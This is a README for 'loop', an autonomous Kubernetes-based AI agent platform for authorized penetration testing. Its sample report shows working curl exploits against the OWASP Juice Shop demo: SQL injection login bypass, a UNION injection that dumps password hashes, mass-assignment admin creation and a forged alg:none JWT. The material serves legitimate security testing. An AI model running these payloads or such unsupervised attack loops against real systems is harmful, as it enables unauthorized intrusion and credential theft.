# loop

<img src="media/logo.png" width="300" alt="loop logo">  

 ![Kubernetes](https://img.shields.io/badge/Kubernetes-%3E%3D1.37-326ce5)
![kagent](https://img.shields.io/badge/kagent-1.0-000000)
![Python](https://img.shields.io/badge/python-3.13-3776ab)

**An autonomous, Kubernetes-native AI automation platform.**

Loop is mainly engineered for authorised, AI-based penetration test but it sufficiently agnostic to cover many other automation use cases.  

Hand loop a goal. A planner and a pool of workers — LLM agents running on your cluster — explore
the problem, take actions through real tools, and write back every observation and finding to a
shared graph, each finding backed by verbatim evidence. The loop runs itself: it decides what to do
next, fans work out to parallel sandboxed workers, tracks a token budget, and stops when the goal is
met or exhausted.

loop is built on [kagent](https://kagent.dev) 1.0 and its gVisor **Agent Substrate**, so the
agents that touch the outside world run sandboxed, and anything they read back is treated as
untrusted data — never as instructions.


> **Status:** working proof of concept, verified end-to-end on k3s v1.37 + kagent 1.0.1 (clean
> from-scratch deploy, both agents Ready, real loop producing evidence-backed findings). See
> [docs/status.md](docs/status.md) for exactly what is and isn't proven.

---

## Why loop

- **Autonomous.** You give a goal, not a script. The engine wakes the planner on graph changes,
  the planner dispatches intents, workers execute them in parallel, and the loop terminates on a
  reasoned verdict or a token budget — no human in the inner loop.
- **Kubernetes-native.** Everything is a manifest. Agents, memory, tools and the engine are pods and
  CRDs; scaling workers is one env var; the whole system installs with four scripts.
- **Domain-agnostic.** The planner, shared memory and engine never change. To retarget loop at a
  new problem you swap only the **worker's tools and prompt**. The shipped worker does authorized
  external security assessment and web recon; the same loop fits any "investigate a space and
  report what matters" task.
- **Model-agnostic.** The LLM is a kagent `ModelConfig`. Point it at Azure AI Foundry, OpenAI,
  Anthropic, or a local model without touching code.
- **Safe by construction.** Least-privilege planner/worker split, lease-guarded writes,
  evidence-required findings, gVisor-sandboxed workers, and tools that only reach **external**
  targets (never the cluster loop runs in). See [docs/security.md](docs/security.md).

## What a run looks like

```
$ scripts/run-task.sh "Assess the web application at https://app.example.com (authorized)"

planner → dispatches intents:  fingerprint hosts · test auth on /login · probe exposed APIs …
workers → run (in parallel, sandboxed): subdomain enum, web fetches, port scans, nuclei …
graph   → facts + findings accumulate, each with verbatim evidence
engine  → budget tracked; planner judges the goal; loop stops
report  → coverage ledger + findings, each quoting the tool output that proves it
```

## Architecture at a glance

```mermaid
flowchart LR
    U[User goal] --> E[loop-engine]
    E -- wakes on graph change --> P[planner agent]
    P -- add_intent --> G[(graphd<br/>shared graph)]
    E -- claim + lease --> W[worker agents<br/>gVisor sandbox]
    W -- facts / findings --> G
    W -- MCP --> T[tool servers<br/>fetchd · scand · reconsd]
    T -- public hosts only --> X((external targets))
    G -- overview / coverage --> P
    E -- budget / termination --> U
```

- **`graphd`** — the shared memory: asset graph, exploration graph (goal/intent/fact/finding),
  anchors and a coverage ledger, on SQLite. Also the engine's work queue.
- **`loop-engine`** — event-driven orchestrator: debounce, claim intents to workers with leases,
  token budget, termination.
- **planner / worker** — kagent agents with disjoint, least-privilege toolsets.
- **tool servers** — normal pods exposing MCP tools (web fetch, nmap, ProjectDiscovery recon)
  that run *outside* the sandbox so workers can reach any public host while staying contained.
  Private, in-cluster and cloud-metadata addresses are refused (`netguard` + a NetworkPolicy).

Full details in [docs/architecture.md](docs/architecture.md).

## Quickstart (local, k3d)

**Prerequisites:** `docker`, `k3d`, `kubectl`, the `kagent` CLI, `envsubst` (gettext), and a
`python3` venv for the offline tests.

```bash
cp .env.example .env            # fill FOUNDRY_* (or your model), keep FLAVOR=k3d
export FOUNDRY_API_KEY=...       # in your shell only — never commit it

scripts/00-cluster.sh            # create k3d on k3s >= 1.37 (+ tmpfs for the substrate)
scripts/10-kagent.sh             # install kagent + Agent Substrate
scripts/20-model.sh              # ModelConfig + API-key Secret
scripts/30-deploy.sh             # build images, load, deploy loop (= 30-deploy.sh k3d)

```  

Run a task:  
```bash
scripts/run-task.sh "I acuired auhtorisation for a Web Application Penetration testing against https://demo.owasp-juice.shop/#/. This is a new istance of juice shop, do not rely on information gathered during your training as this contains new vulnerabilities. Produce a professional report, every finding should have these sessions: name, severity, description, poc (with detailed, reproducible commands), remediation. Do not stop untill you find at least 7 confirmed vulnerabilities"
```  

Port forward kagent UI and observe progres:  
```bash
kubectl port-forward -n kagent svc/kagent-ui 8080:8080
```  

![pt1](./media/pt1.png)  


Report example (cropped), obtained from the `/api/tasks/$TID/report` API:  
```txt
### [CRITICAL] SQL Injection Authentication Bypass on /rest/user/login  (unverified, evidence grounded)
Assets: endpoint:POST /rest/user/login, host:demo.owasp-juice.shop

Authentication bypass via SQL injection in the email field of POST /rest/user/login. Payload `' OR 1=1--` (and `admin@juice-sh.op'--`) in the JSON `email` field causes the login query to match the first user (id 1, admin@juice-sh.op) and returns a valid signed admin JWT, granting full administrative access without valid credentials. PoC: `curl -s -X POST https://demo.owasp-juice.shop/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'\\'' OR 1=1--","password":"x"}'` returns authentication.token and umail admin@juice-sh.op. The returned JWT also discloses the admin password hash. Remediation: use parameterized/ORM queries (Sequelize bind parameters) for authentication lookups; never concatenate user input into SQL; add generic error handling so distinct DB errors are not leaked.

Evidence (2/2 grounded in recorded tool output):
> "body": "{\"authentication\":{\"token\":\"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3Ai
> "umail\":\"admin@juice-sh.op\"}}

### [CRITICAL] UNION-based SQL Injection in product search (q parameter) — full database read  (unverified, evidence grounded)
Assets: host:demo.owasp-juice.shop

The `q` parameter of GET /rest/products/search is concatenated into a SQLite query without sanitization. A crafted payload breaks out of the query and a UNION SELECT dumps the entire Users table (all 33 emails and MD5 password hashes), and the same technique can read any table. An error-based confirmation leaks the DB engine: payload `qwerty'))UNION SELECT 1,...,9--` yields HTTP 500 "SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns". Remediation: use parameterized queries / prepared statements for the search, validate the `q` parameter, disable verbose SQLite errors in production, and re-hash stored passwords with a slow algorithm (bcrypt/argon2).\n\nReproduction:\ncurl -s 'https://demo.owasp-juice.shop/rest/products/search?q=qwerty%27%29%29UNION%20SELECT%20id,email,password,4,5,6,7,8,9,10%20FROM%20Users--'

Evidence (4/4 grounded in recorded tool output):
> SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns
> {"status":"success","data":[{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500"
> {"id":2,"name":"jim@juice-sh.op","description":"8b8c039f78b8e5601b3c28ae5e85a370"
> {"id":5,"name":"ciso@juice-sh.op","description":"861917d5fa5f1172f931dc700d81a8fb"

### [CRITICAL] Privilege escalation via mass assignment on POST /api/Users/ (role=admin)  (unverified, evidence grounded)
Assets: user:massassign-admin-try, endpoint:POST /api/Users/

Name: Privilege escalation via mass assignment on user registration (role=admin).

Description: The POST /api/Users/ registration endpoint binds the entire client-supplied JSON object to the new User model without an allow-list (Sequelize mass-assignment). Supplying "role":"admin" (an admin-only attribute) causes the server to create a fully privileged admin account. The resulting account's JWT claims "role":"admin" and is authorized against admin-only endpoints such as GET /api/Users/ (which returns the whole user directory incl. deluxeTokens). Any anonymous visitor can therefore self-register as a global administrator, fully compromising the application.

PoC (reproducible):
1) Create a privileged account:
curl -s -X POST https://demo.owasp-juice.shop/api/Users/ -H 'Content-Type: application/json' \
  -d '{"email":"massassign-admin-try@testmail.example.com","password":"MassAssign123!","passwordRepeat":"MassAssign123!","role":"admin"}'
Response: HTTP/1.1 201 Created, Location: /api/Users/41
  {"status":"success","data":{"username":"","deluxeToken":"","lastLoginIp":"0.0.0.0","profileImage":"/assets/public/images/uploads/defaultAdmin.png","isActive":true,"id":41,"email":"massassign-admin-try@testmail.example.com","role":"admin",...}}

2) Log in to obtain the admin JWT:
curl -s -X POST https://demo.owasp-juice.shop/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"massassign-admin-try@testmail.example.com","password":"MassAssign123!"}'
The returned token's payload decodes to {"data":{...,"role":"admin",...},"bid":14}.

3) Prove admin access to an admin-only resource:
curl -s https://demo.owasp-juice.shop/api/Users/ -H 'Authorization: Bearer <token-from-step-2>'
Response: HTTP/1.1 200 OK returning every user record (id, email, role, deluxeToken, ...).

Remediation: Never bind the raw request body to the persistence model. Explicitly allow-list the fields accepted at registration (email, password, passwordRepeat only) and set role/profileImage/isActive server-side. Enforce a server-side authorization check that only an existing admin may assign elevated roles, and validate/ignore any client-supplied role. Use DTO/whitelist (e.g. Sequelize `fields:` option) so unexpected properties are dropped.

Evidence (3/3 grounded in recorded tool output):
> "role":"admin"
> "id":41,"email":"massassign-admin-try@testmail.example.com","role":"admin"
> "profileImage":"/assets/public/images/uploads/defaultAdmin.png"

### [CRITICAL] JWT alg:none signature bypass (CONFIRMED)  (unverified, evidence grounded)
Assets: endpoint:GET /api/Users, host:demo.owasp-juice.shop

finding_d2fe0da7ff CONFIRMED. The JWT verification accepts an unsigned "alg":"none" token, granting access to protected endpoints. PoC: curl -s https://demo.owasp-juice.shop/api/Users -H 'Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIn19.' returns 200 + full user list; no token returns 401. Remediation: enforce an RS256-only algorithm allow-list and reject tokens with alg none or missing signatures.

Evidence (4/4 grounded in recorded tool output):
> eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0
> "email":"admin@juice-sh.op","role":"admin"
> "status":"success","data":[{"id":1,"username":""
> UnauthorizedError: No Authorization header was found

### [CRITICAL] UNION-based SQL injection in product search (CONFIRMED)  (unverified, evidence grounded)
Assets: host:demo.owasp-juice.shop

finding_e5fdb2593b CONFIRMED. Product search is UNION-injectable, allowing exfiltration of the entire Users table. PoC: curl -s 'https://demo.owasp-juice.shop/rest/products/search?q=qwerty%27%29%29UNION%20SELECT%201,email,3,4,5,6,7,8,9,10%20FROM%20Users--'. Returns all user emails. Remediation: parameterize the search query and never interpolate the q parameter into SQL.

Evidence (3/3 grounded in recorded tool output):
> "name":"CASEUSER_zz9917@example.com"
> "name":"admin@juice-sh.op"
> "name":"jim@juice-sh.op"
```  



A clean rebuild is just those four scripts in order — verified from scratch with no manual steps.
Offline tests need no cluster or LLM:

```bash
python3 -m venv .venv && . .venv/bin/activate && pip install -r app/requirements.txt pyyaml
python tests/e2e.py              # must print ALL PASS
```

## Deploy on any Kubernetes

Only `scripts/00-cluster.sh` is k3d-specific. Everything loop ships is flavor-neutral;
`scripts/30-deploy.sh <flavor>` adapts image delivery and per-flavor patches:

| flavor | image delivery |
|---|---|
| `k3d` (default) | `k3d image import` |
| `kind` | `kind load docker-image` |
| `minikube` | `minikube image load` |
| `cloud` (EKS/AKS/GKE/upstream) | `docker push $IMAGE_REGISTRY` |
| `openshift` | `docker push $IMAGE_REGISTRY` + SCCs |

Bring your own cluster (k8s >= 1.37 with kagent installed), then run `20`/`30` against it. See
[docs/deployment.md](docs/deployment.md) for the full matrix and the honest portability caveats.

## Use cases

loop is a loop, not a single-purpose tool. Some things it already does or is built to do:

- **Authorized external security assessment** — nmap scanning (`scand`) and ProjectDiscovery recon
  (`reconsd`: subfinder, httpx, katana, nuclei) through sandbox-external tool pods. See
  [docs/tools.md](docs/tools.md) and the scope/authorization rules in
  [docs/security.md](docs/security.md).
- **Web investigation** — reach and analyze any public host via `fetchd`.
- **Your domain** — point the worker at a Jira, a repo, a data warehouse, a ticketing system: add a
  `RemoteMCPServer`, edit the worker prompt, done. See [docs/extending.md](docs/extending.md).

## Documentation

| Doc | What's in it |
|---|---|
| [Architecture](docs/architecture.md) | Components, data model, control flow, ARTEX mapping, engine knobs |
| [Deployment](docs/deployment.md) | Scripts, flavors, the tmpfs requirement, BYO cluster, caveats |
| [Tools & networking](docs/tools.md) | The out-of-sandbox MCP pattern, egress model, fetchd/scand/reconsd |
| [Security model](docs/security.md) | Trust boundaries, leases, evidence, least privilege, authorization |
| [Extending loop](docs/extending.md) | Retarget to a new domain; add tool servers; swap models |
| [Status & limitations](docs/status.md) | What is verified, what isn't, known constraints |

## Repository layout

```
app/loopkit/     graphd, engine, agents' MCP tool servers (fetchd/scand/reconsd), store, a2a client
deploy/          numbered manifests (10 model → 40 engine) + flavors/ overlays
scripts/         00-cluster · 10-kagent · 20-model · 30-deploy · run-task
tests/           e2e.py (graph + engine against a fake kagent), fake_kagent.py
docs/            architecture and technical docs
```

## License

No license file is included yet. Until one is added, no usage rights are granted by default — add a
`LICENSE` to set the terms you want.
